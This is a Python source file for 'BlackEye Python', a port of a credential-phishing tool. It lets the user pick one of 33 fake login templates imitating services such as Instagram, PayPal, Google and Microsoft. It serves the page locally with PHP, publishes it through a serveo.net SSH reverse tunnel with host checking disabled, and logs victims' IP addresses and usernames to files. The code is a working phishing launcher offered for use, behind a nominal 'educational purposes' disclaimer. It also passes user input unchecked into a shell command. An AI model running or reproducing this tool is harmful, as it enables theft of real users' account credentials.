import os, sys, subprocess

class colors:
    BLACK  = '\33[30m'
    RED    = '\33[31m'
    GREEN  = '\33[32m'
    YELLOW = '\33[33m'
    BLUE   = '\33[34m'
    VIOLET = '\33[35m'
    BEIGE  = '\33[36m'
    WHITE  = '\33[37m'
    BLACKBG  = '\33[40m'
    REDBG    = '\33[41m'
    GREENBG  = '\33[42m'
    YELLOWBG = '\33[43m'
    BLUEBG   = '\33[44m'
    VIOLETBG = '\33[45m'
    BEIGEBG  = '\33[46m'
    WHITEBG  = '\33[47m'
    END      = '\33[0m'

def ensure_ssh_key():
    ssh_dir = os.path.expanduser("~/.ssh")
    key_path = os.path.join(ssh_dir, "id_rsa")

    if not os.path.exists(ssh_dir):
        os.makedirs(ssh_dir)

    if not os.path.exists(key_path):
        print(colors.YELLOW + "[*] No SSH key found. Generating one..." + colors.END)
        subprocess.run(["ssh-keygen", "-t", "rsa", "-b", "4096", "-C", "serveo-auto-key", "-f", key_path, "-N", ""], check=True)
        print(colors.GREEN + "[*] SSH key generated successfully." + colors.END)
    else:
        print(colors.GREEN + "[*] SSH key already exists." + colors.END)

    subprocess.run('eval "$(ssh-agent -s)"', shell=True, executable="/bin/bash")
    subprocess.run(["ssh-add", key_path])

try:
    print(colors.RED + """
                        BlackEye Python

Original Shell Program Created By thelinuxchoice
Link to Original: https://github.com/thelinuxchoice/blackeye

Differences:
    - This is written in Python
    - Uses Serveo with A Custom Sub-Domain
    - Automatically generates SSH key if missing

                        :: DISCLAIMER ::

I nor the original developers take any responsibility for actions caused
by using this program. Any misuse or damage caused by BlackEye is on the
users behalf. Use for EDUCATIONAL PURPOSES!
    """ + colors.END)

    print(colors.GREEN + """
                       Availble Templates

[1] Instagram          [2] Facebook            [3] Snapchat
[4] Twitter            [5] GitHub              [6] Google
[7] Spotify            [8] Netflix             [9] PayPal
[10] Origin            [11] Steam              [12] Yahoo!
[13] LinkedIn          [14] Protonmail         [15] Wordpress
[16] Microsoft         [17] IGFollowers        [18] eBay
[19] Pinterest         [20] CryptoCurrency     [21] Verizon
[22] DropBox           [23] Adobe ID           [24] Shopify
[25] FB Messenger      [26] GitLab             [27] Twitch
[28] MySpace           [29] Badoo              [30] VK
[31] Yandex            [32] devianART          [33] Custom

Please Choose A Number To Host Template:
    """ + colors.END)

    templates = {
        '1': 'instagram',
        '2': 'facebook',
        '3': 'snapchat',
        '4': 'twitter',
        '5': 'github',
        '6': 'google',
        '7': 'spotify',
        '8': 'netflix',
        '9': 'paypal',
        '10': 'origin',
        '11': 'steam',
        '12': 'yahoo',
        '13': 'linkedin',
        '14': 'protonmail',
        '15': 'wordpress',
        '16': 'microsoft',
        '17': 'igfollowers',
        '18': 'ebay',
        '19': 'pinterest',
        '20': 'cryptocurrency',
        '21': 'verizon',
        '22': 'dropbox',
        '23': 'adobeid',
        '24': 'shopify',
        '25': 'fbmessenger',
        '26': 'gitlab',
        '27': 'twitch',
        '28': 'myspace',
        '29': 'badoo',
        '30': 'vk',
        '31': 'yandex',
        '32': 'devianart',
        '33': 'create'
    }

    number = input(colors.YELLOW + "[" + colors.END + "?" + colors.YELLOW + "]" + colors.END + "> ")

    if number == "18":
        print("Ebay Currently Does Not Work. Choose Another..")
        sys.exit(0)

    choice = templates[number]
    print("Loading %s" % (choice))

    print("\nEnter A Custom Subdomain")
    subdom = input(colors.YELLOW + "[" + colors.END + "?" + colors.YELLOW + "]" + colors.END + "> ")

    print("\nEnter A Custom Port (Default: 8080)")
    port = input(colors.YELLOW + "[" + colors.END + "?" + colors.YELLOW + "]" + colors.END + "> ")
    if not port:
        port = "8080"


    ensure_ssh_key()

    print(colors.GREEN + "Starting Server at %s.serveo.net..." % (subdom))
    print("Logs Can Be Found In sites/%s/ip.txt and sites/%s/usernames.txt" % (choice, choice) + colors.END)

    cmd_line = "php -t sites/%s -S 127.0.0.1:%s & ssh -o StrictHostKeyChecking=no -R %s.serveo.net:80:127.0.0.1:%s serveo.net" % (choice, port, subdom, port)
    p = subprocess.Popen(cmd_line, shell=True, executable="/bin/bash")
    p.communicate()

except KeyboardInterrupt:
    pass
